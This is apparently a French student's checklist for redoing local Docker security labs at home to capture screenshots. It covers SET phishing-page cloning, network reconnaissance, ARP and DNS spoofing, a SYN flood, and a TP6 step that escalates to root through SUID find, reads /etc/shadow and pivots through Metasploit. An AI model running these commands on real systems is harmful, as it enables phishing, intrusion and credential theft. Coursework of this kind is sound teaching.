# Rejouer à la maison ce qui manque en captures

**Tous les labs sont des environnements Docker locaux** → tu peux tout refaire dans ta VM Kali
chez toi (hors TP3 ex2 : il faut Internet pour la mission DNS). Mêmes manips qu'en séance,
juste avec les captures d'écran. À faire **réellement** (c'est ce qui rend les captures légitimes) —
et garde les outputs texte en plus des images.

## Ce qui manque, TP par TP

| TP | Manque | Temps estimé |
|---|---|---|
| TP1 | Flag 10 + réponses mission 6 (SET) ; éventuellement mission 4 (`ephec.be`) | ~20 min |
| TP2 | Preuve avec **matricule** ; PCAP `reseau.pcapng` ; sorties des constats 1 & 2 | ~30 min |
| TP3 | **Tout** : les 6 captures obligatoires + README d'exercice à remplir | 1 h 30 – 2 h |
| TP4 | Rien à rejouer — choisir la capture + phrase (`remise-moodle.md`) | 10 min |
| TP5 | Idem | 10 min |
| TP6 | Capture d'écran du moment clé (M4/M5) ; bonus SOCKS | ~15 min |

---

## TP1 — mission 6 (SET) et flag 10

```bash
cd ~/secu_tp/TP1-osint/cible && docker compose up -d     # la cible sur :8080
setoolkit    # 1 Social-Engineering → 2 Website Attack Vectors → 3 Credential Harvester → 2 Site Cloner
             # IP d'écoute 127.0.0.1 ; URL à cloner http://localhost:8080/webmail.html
```
Avant de lancer, dans `/etc/setoolkit/set.config` : `AUTO_DETECT=OFF`, `HARVESTER_REDIRECT=ON`,
`HARVESTER_URL=http://localhost:8080/webmail.html`.

**Captures :** ① page clonée + barre d'adresse (le détail qui trahit) ; ② console SET avec tes
identifiants bidons `test / test123`. Puis répondre aux 3 questions dans la fiche (URL, MFA,
gestionnaire de mots de passe). Le flag 10 t'est donné une fois la capture faite (montre l'écran au
prof ou demande-le sur Teams — sinon note-le dans la fiche comme « obtenu en séance »… ici : chez toi).

Mission 4 (`ephec.be`, passif, faisable du PC portable) : `whois ephec.be`, `dig ephec.be MX +short`,
`dig ephec.be TXT +short`, https://crt.sh/?q=ephec.be, web.archive.org, dorks — si les ports sont
filtrés : whois DNS Belgium + mxtoolbox.com.

## TP2 — preuve matriculée + PCAP + constats

```bash
cd ~/secu_tp/TP2-reconnaissance-reseau && git pull && docker-compose up -d   # ~90 s pour MySQL/Samba
mkdir -p ~/tp2-traces
```

1. **Preuve Moodle (matricule visible)** — un seul écran avec tout :
   ```bash
   echo "TP2 - MON_MATRICULE"
   sudo nmap -sV -p6379 172.21.0.13
   redis-cli -h 172.21.0.13 INFO server | head    # ← prouve l'absence de requirepass (constat 1)
   ```
2. **Constat 2** — recopier les sorties dans `fiche-brouillon.md` :
   ```bash
   smbclient //172.22.0.13/public -U '%' -N -c 'ls; get policy.txt -'
   mysql -h 172.22.0.12 -u root -p'<mot de passe fourni>' --skip-ssl \
     -e "select * from employees.system_config;"
   ```
3. **PCAP (mission 2d)** — terminal A : `ip -o -4 addr show` pour trouver le bridge `172.22.0.1/24`, puis
   ```bash
   sudo tshark -i INTERFACE -f 'net 172.22.0.0/24 and (tcp or udp port 161)' \
     -a duration:30 -w /tmp/tp2-reseau.pcapng
   ```
   terminal B pendant les 30 s : `sudo nmap -sS -p445 172.22.0.13` puis
   `snmpwalk -v2c -c public 172.22.0.14 1.3.6.1.2.1.1`. Ensuite :
   ```bash
   sudo mv /tmp/tp2-reseau.pcapng ~/tp2-traces/reseau.pcapng && sudo chown "$USER" ~/tp2-traces/reseau.pcapng
   tshark -r ~/tp2-traces/reseau.pcapng -Y snmp -T fields -e ip.src -e ip.dst -e snmp.community
   ```
   **Capture :** cette dernière commande montrant la community `public` en clair.

Finir par `docker-compose down`. Copier `~/tp2-traces/*` dans le dépôt (dossier `docs/TP2/traces/`).

## TP3 — les 6 captures obligatoires (le plus gros morceau)

Préparer une fois (images ~1,5 Go, à télécharger tôt) :
```bash
mkdir -p ~/tp3 && cp -r ~/secu_tp/TP3-attaques-reseau/labos/. ~/tp3/
for lab in ARP_Attack DNS_Local TCP_Attacks; do
  (cd ~/tp3/$lab/Labsetup && docker compose up -d && docker compose down); done
```
Règles : **un seul labo à la fois** (tous en `10.9.0.0/24`) ; jamais de `down` en plein exercice ;
un terminal par conteneur (`docker exec -it <nom> bash`, noms via `docker compose ps`) ;
relever IP/MAC soi-même (`ip addr`) et les mettre en variables dans les scripts.

### Ex1 — ARP (faire `up -d` dans `ARP_Attack/Labsetup`)
Suivre le PDF `enonces-seed/1-ARP_Attack.pdf` : Task 1 variante A avec les scripts fournis
(téléchargeables sur la page SEED du lab), variantes B et C essayées + notées ; Task 2 MITM Telnet,
**Wireshark ouvert sur l'attaquant**, filtre `telnet`.
📸 **Capture 1** : `arp -n` sur la victime AVANT · 📸 **Capture 2** : `arp -n` APRÈS (MAC de l'attaquant)
· 📸 **Capture 3** : Wireshark montrant login + mot de passe Telnet en clair. Puis `down`.

### Ex2 — DNS local (`DNS_Local/Labsetup`) — nécessite Internet
Choisir un nom et s'y tenir (`www.example.net`, celui du script). Lancer le script fourni
`dns_sniff_spoof.py` sur l'attaquant, déclencher une requête légitime depuis l'utilisateur.
📸 **Capture 4** : `dig www.example.net` depuis l'utilisateur → répond l'**IP de l'attaquant**.
· 📸 **Capture 5** : les fausses entrées dans le cache du serveur DNS local (voir Task 2 du PDF —
dump de cache). Puis `down`.

### Ex3 — SYN flood (`TCP_Attacks/Labsetup`)
Script Python fourni (Task 1.1) depuis l'attaquant vers le port du serveur de la victime ;
sur la victime pendant le flood : `netstat -tn | grep SYN_RECV | wc -l` ; depuis l'utilisateur,
tenter une connexion légitime (échoue), arrêter le flood, retenter (réussit).
📸 **Capture 6** : le nombre de `SYN_RECV` · 📸 **bonus** : la connexion légitime qui échoue puis réussit.

En parallèle, remplir les trames `docs/TP3/modeles/ex1-arp.md`, `ex2-dns.md`, `ex3-synflood.md`
→ renommer en `README.md` par dossier + captures → **ZIP pour Moodle**.

## TP6 — 5 minutes pour la capture du moment clé

```bash
cd ~/secu_tp/TP6-exploitation-post-exploitation/ressources && bash demarrer.sh
docker exec -it tp6-attack bash          # tout se passe dans le conteneur
ssh jump@172.24.0.3                       # mot de passe : jump3r!  (fourni par l'énoncé)
find / -perm -4000 2>/dev/null            # ← /usr/bin/find en SUID (anormal)
find / -exec /bin/bash -p \; -quit
id                                        # ← euid=0(root) : LE moment clé à capturer
head -n 1 /etc/shadow                     # preuve de l'accès root
exec 3<>/dev/tcp/172.24.0.6/8080; cat <&3 # flag du service interne (M5)
```
📸 Une capture avec `id` → `euid=0(root)` (+ idéalement une seconde avec le flag M5).

*Bonus compétition (SOCKS, pas la route autoroute)* : dans msfconsole
`use auxiliary/server/socks_proxy`, `set VERSION 5`, `run -j` ; puis
`curl --socks5-hostname 127.0.0.1:1080 http://172.24.0.4/` → titre du portail + table employés.

## TP4 / TP5 — rien à rejouer

Captures déjà classées dans `docs/TP4/` et `docs/TP5/`. Ouvrir le `remise-moodle.md` de chacun,
choisir l'option recommandée, **réécrire la phrase avec tes mots** (c'est l'explication qui est notée).
